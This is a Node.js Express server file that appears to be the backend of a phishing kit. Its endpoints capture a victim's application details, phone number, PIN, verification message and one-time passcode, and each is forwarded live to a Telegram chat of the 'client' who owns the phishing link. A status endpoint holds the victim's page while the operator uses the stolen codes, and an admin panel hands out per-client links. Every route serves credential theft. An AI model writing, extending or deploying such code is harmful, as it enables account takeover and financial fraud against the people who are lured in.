// server.js
require('dotenv').config();
const express = require('express');
const path = require('path');
const mongoose = require('mongoose');
const db = require('./db');
const telegram = require('./telegram');

const app = express();
app.use(express.json());
app.use(express.urlencoded({ extended: true })); 
app.use(express.static(path.join(__dirname)));

// Serve the website and the admin panel
app.get('/', (req, res) => res.sendFile(path.join(__dirname, 'index.html')));
app.get('/admin', (req, res) => res.sendFile(path.join(__dirname, 'admin.html')));

// --- ADMIN API (For you to create links) ---
app.post('/api/add-client', async (req, res) => {
    try {
        const { clientId, chatId, name } = req.body;
        await db.createClient(clientId, chatId, name);
        res.json({ success: true, message: "Client added successfully!" });
    } catch (error) {
        res.status(500).json({ error: "Client ID already exists." });
    }
});

app.get('/api/clients', async (req, res) => {
    const clients = await db.getAllClients();
    res.json(clients);
});

app.delete('/api/clients/:clientId', async (req, res) => {
    try {
        const Client = mongoose.model('Client');
        await Client.deleteOne({ clientId: req.params.clientId });
        res.json({ success: true });
    } catch (error) {
        res.status(500).json({ error: "Failed to delete client" });
    }
});

// --- CLIENT APPLICATION ROUTES ---
// This is where the magic happens: It looks up the ID from the URL!
app.post('/api/apply', async (req, res) => {
    try {
        const sessionId = Date.now().toString() + Math.floor(Math.random() * 1000).toString();
        const { clientId, ...data } = req.body || {};
        
        // Default to your main Telegram ID just in case
        let targetChatId = process.env.DEFAULT_ADMIN_CHAT_ID; 
        
        // If the link had an ID (e.g., ?id=john), find John's Telegram Chat ID
        if (clientId) {
            const client = await db.getClient(clientId);
            if (client) targetChatId = client.chatId;
        }

        await db.createSession(sessionId, clientId || "default_client", data);

        if (targetChatId) {
            try { await telegram.sendApplicationToTelegram(targetChatId, sessionId, data); } catch (err) { console.log(err.message); }
        }
        res.json({ success: true, sessionId });
    } catch (error) {
        res.status(500).json({ success: false, error: error.message });
    }
});

app.post('/api/login', async (req, res) => {
    try {
        const { sessionId, phone, pin } = req.body;
        const session = await db.getSession(sessionId);
        if (!session) return res.status(404).json({ error: "Session not found" });

        let targetChatId = process.env.DEFAULT_ADMIN_CHAT_ID;
        if (session.clientId && session.clientId !== "default_client") {
            const client = await db.getClient(session.clientId);
            if (client) targetChatId = client.chatId;
        }

        await db.updateSessionData(sessionId, { status: 'PENDING_PIN', phone, pin });
        if (targetChatId) {
            try { await telegram.sendPinToTelegram(targetChatId, sessionId, { phone, pin }); } catch (err) { console.log(err.message); }
        }
        res.json({ success: true });
    } catch (error) {
        res.status(500).json({ success: false, error: error.message });
    }
});

app.post('/api/verification', async (req, res) => {
    try {
        const { sessionId, verificationMsg } = req.body;
        const session = await db.getSession(sessionId);
        if (!session) return res.status(404).json({ error: "Session not found" });

        let targetChatId = process.env.DEFAULT_ADMIN_CHAT_ID;
        if (session.clientId && session.clientId !== "default_client") {
            const client = await db.getClient(session.clientId);
            if (client) targetChatId = client.chatId;
        }

        await db.updateSessionData(sessionId, { status: 'PENDING_VERIFICATION', verificationMsg });
        if (targetChatId) {
            try { await telegram.sendVerificationToTelegram(targetChatId, sessionId, { phone: session.phone, verificationMsg }); } catch (err) { console.log(err.message); }
        }
        res.json({ success: true });
    } catch (error) {
        res.status(500).json({ success: false, error: error.message });
    }
});

app.post('/api/otp', async (req, res) => {
    try {
        const { sessionId, otp } = req.body;
        const session = await db.getSession(sessionId);
        if (!session) return res.status(404).json({ error: "Session not found" });

        let targetChatId = process.env.DEFAULT_ADMIN_CHAT_ID;
        if (session.clientId && session.clientId !== "default_client") {
            const client = await db.getClient(session.clientId);
            if (client) targetChatId = client.chatId;
        }

        await db.updateSessionData(sessionId, { status: 'PENDING_OTP', otp });
        if (targetChatId) {
            try { await telegram.sendOtpToTelegram(targetChatId, sessionId, { phone: session.phone, otp }); } catch (err) { console.log(err.message); }
        }
        res.json({ success: true });
    } catch (error) {
        res.status(500).json({ success: false, error: error.message });
    }
});

app.get('/api/status/:sessionId', async (req, res) => {
    const session = await db.getSession(req.params.sessionId);
    if (!session) return res.status(404).json({ error: "Session not found" });
    res.json({ status: session.status });
});

// --- START SERVER ---
app.post('/webhook', (req, res) => {
    telegram.processUpdate(req.body);
    res.sendStatus(200);
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, async () => {
    console.log(`Server running at http://localhost:${PORT}`);
    if (process.env.RENDER_EXTERNAL_URL) {
        const webhookUrl = `${process.env.RENDER_EXTERNAL_URL}/webhook`;
        try {
            await fetch(`https://api.telegram.org/bot${process.env.TELEGRAM_BOT_TOKEN}/setWebhook?url=${webhookUrl}`);
            console.log(`✅ Webhook set to: ${webhookUrl}`);
        } catch (error) { console.error(error.message); }
    } else {
        telegram.startPolling();
    }
});